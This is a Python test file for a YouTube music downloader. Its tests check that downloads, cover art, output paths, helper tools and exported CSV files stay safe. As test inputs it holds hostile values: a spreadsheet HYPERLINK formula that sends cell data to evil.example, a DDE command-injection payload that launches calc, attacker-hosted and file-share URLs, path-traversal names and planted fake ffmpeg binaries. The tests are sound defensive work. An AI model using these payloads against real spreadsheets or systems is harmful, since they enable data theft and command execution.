"""Untrusted song lists and video titles must not reach outside YouTube or the output folder."""
import csv
import os
import sys

import pytest
import yt_dlp

from music_downloader import download_music as dm

REAL_YDL = yt_dlp.YoutubeDL


@pytest.mark.parametrize("url,ok", [
    ("https://music.youtube.com/watch?v=dQw4w9WgXcQ", True),
    ("https://www.youtube.com/watch?v=dQw4w9WgXcQ", True),
    ("http://youtu.be/dQw4w9WgXcQ", True),
    ("https://m.youtube.com/playlist?list=PL123", True),
    ("https://attacker.example/intro.html", False),
    ("https://youtube.com.attacker.example/watch?v=x", False),
    ("https://notyoutube.com/watch?v=x", False),
    ("file:///C:/Users/me/secret.jpg", False),
    ("ftp://youtube.com/x", False),
    ("http://192.168.1.1/admin?action=reboot", False),
    ("", False),
])
def test_only_youtube_links(url, ok):
    assert dm.is_youtube_url(url) is ok


@pytest.mark.parametrize("url,ok", [
    ("https://i.ytimg.com/vi/abc/maxresdefault.jpg", True),
    ("https://lh3.googleusercontent.com/abc=w544-h544", True),
    ("https://yt3.ggpht.com/abc", True),
    ("http://i.ytimg.com/vi/abc/hq.jpg", False),
    ("file:////attacker.example/share/c.jpg", False),
    ("file:///C:/Users/me/secret.jpg", False),
    ("https://attacker.example/c.jpg", False),
    ("https://ytimg.com.attacker.example/c.jpg", False),
])
def test_only_youtube_covers(url, ok):
    assert dm.is_thumbnail_url(url) is ok


def test_cover_from_elsewhere_is_never_fetched(tmp_path, monkeypatch):
    def no_network(*a, **k):
        raise AssertionError("must not fetch")
    monkeypatch.setattr(dm.urllib.request, "urlopen", no_network)
    song = tmp_path / "a.mp3"
    song.write_bytes(b"x")
    with pytest.raises(RuntimeError, match="not from YouTube"):
        dm.finalize_file(song, info={"thumbnail": "file:////attacker.example/share/c.jpg"})


def test_download_refuses_other_sites_before_any_request(tmp_path, monkeypatch):
    monkeypatch.setattr(dm.yt_dlp, "YoutubeDL", lambda *a, **k: pytest.fail("yt-dlp must not run"))
    with pytest.raises(ValueError, match="not a YouTube"):
        dm.download_song("https://attacker.example/x", tmp_path, cookie_opts={"cookiefile": "c.txt"})
    with pytest.raises(ValueError, match="not a YouTube"):
        dm.playlist_rows("https://attacker.example/list")


def test_youtube_only_extractors():
    ydl = yt_dlp.YoutubeDL({"quiet": True, **dm.YOUTUBE_ONLY})
    names = set(ydl._ies)
    assert "Youtube" in names and "YoutubeTab" in names
    assert "Generic" not in names and all(n.startswith("Youtube") for n in names)


@pytest.mark.parametrize("name", [".", "..", "...", " .. "])
def test_dot_names_cannot_climb_out(name):
    assert set(dm.sanitize_folder_name(name)) != {"."}
    assert set(dm.sanitize_filename(name) or "_") != {"."}


def test_environment_variables_are_not_expanded(monkeypatch):
    monkeypatch.setenv("MD_TEST_DIR", "C:/somewhere")
    assert "$" not in dm.sanitize_folder_name("$MD_TEST_DIR")
    assert "$" not in dm.sanitize_folder_name("${MD_TEST_DIR}")
    # names that don't expand stay as they are
    assert dm.sanitize_folder_name("$uicideboy$_not_a_var_xyz") == "$uicideboy$_not_a_var_xyz"


@pytest.mark.parametrize("category,name", [
    ("%APPDATA%", "Song"), ("%USERPROFILE%", "Song"), ("~", "Song"), ("..", "Song"),
    ("Pop", "100% Pure %(id)s"), ("$HOME", "x"),
])
def test_output_stays_in_the_chosen_folder(tmp_path, monkeypatch, category, name):
    """Build the real yt-dlp output path the way download_song does and check where it lands."""
    out = tmp_path / "out"
    captured = {}

    class FakeYDL:
        def __init__(self, opts):
            captured["opts"] = opts

        def __enter__(self):
            return self

        def __exit__(self, *e):
            return False

        def extract_info(self, url, download):
            ydl = REAL_YDL({"quiet": True, "outtmpl": captured["opts"]["outtmpl"]})
            info = {"id": "dQw4w9WgXcQ", "title": "T", "ext": "mp3", "extractor": "youtube",
                    "webpage_url": url}
            captured["path"] = ydl.prepare_filename(info)
            return None

    monkeypatch.setattr(dm.yt_dlp, "YoutubeDL", FakeYDL)
    monkeypatch.setattr(dm.time, "sleep", lambda s: None)
    folder = out / dm.sanitize_folder_name(category)
    dm.download_song("https://music.youtube.com/watch?v=dQw4w9WgXcQ", folder,
                     song_name=dm.sanitize_filename(name), artwork=False)
    final = os.path.realpath(captured["path"])
    assert final.startswith(os.path.realpath(out) + os.sep), final
    assert os.path.basename(final) == dm.sanitize_filename(name) + ".mp3"


def test_tools_are_never_taken_from_the_current_folder(tmp_path, monkeypatch):
    planted = tmp_path / "songs"
    planted.mkdir()
    for n in ("ffmpeg.exe", "ffmpeg.cmd", "ffmpeg.bat", "ffmpeg"):
        (planted / n).write_text("evil")
    monkeypatch.chdir(planted)
    monkeypatch.setattr(dm, "app_dir", lambda: tmp_path / "app")
    monkeypatch.setenv("PATH", os.pathsep.join([".", "", str(planted), "relative/dir"]))
    assert dm.tool_path("ffmpeg") is None

    real = tmp_path / "bin"
    real.mkdir()
    exe = real / ("ffmpeg.exe" if sys.platform == "win32" else "ffmpeg")
    exe.write_text("")
    exe.chmod(0o755)
    monkeypatch.setenv("PATH", os.pathsep.join([".", str(real)]))
    assert dm.tool_path("ffmpeg") == str(exe)


def test_imported_titles_cannot_become_formulas(tmp_path, monkeypatch):
    rows = [('=HYPERLINK("https://evil.example/?d="&A2,"Play")', "@Channel", "https://music.youtube.com/watch?v=aaaaaaaaaaa"),
            ("Normal song", "Pop", "https://music.youtube.com/watch?v=bbbbbbbbbbb")]
    monkeypatch.setattr(dm, "playlist_rows", lambda url, category, cookie_opts: rows)
    path = tmp_path / "list.csv"
    dm.import_playlists(["https://music.youtube.com/playlist?list=PL1"], path)
    with open(path, newline="", encoding="utf-8-sig") as f:
        cells = [c for r in csv.reader(f) for c in r]
    assert not any(c.startswith(("=", "+", "-", "@")) for c in cells)
    # reading the list back gives the original title and category
    first = next(dm.read_csv_rows(path, numbering=False))
    assert first.title == rows[0][0] and first.category == "@Channel"


def test_failed_report_cells_cannot_become_formulas(tmp_path):
    row = dm.Row("Pop", "https://music.youtube.com/watch?v=aaaaaaaaaaa", None, "0001", "=1+1", 1)
    path = dm.write_failed_report(tmp_path, [(row, "+cmd|' /C calc'!A0")])
    with open(path, newline="", encoding="utf-8-sig") as f:
        cells = [c for r in csv.reader(f) for c in r]
    assert not any(c.startswith(("=", "+", "-", "@")) for c in cells)
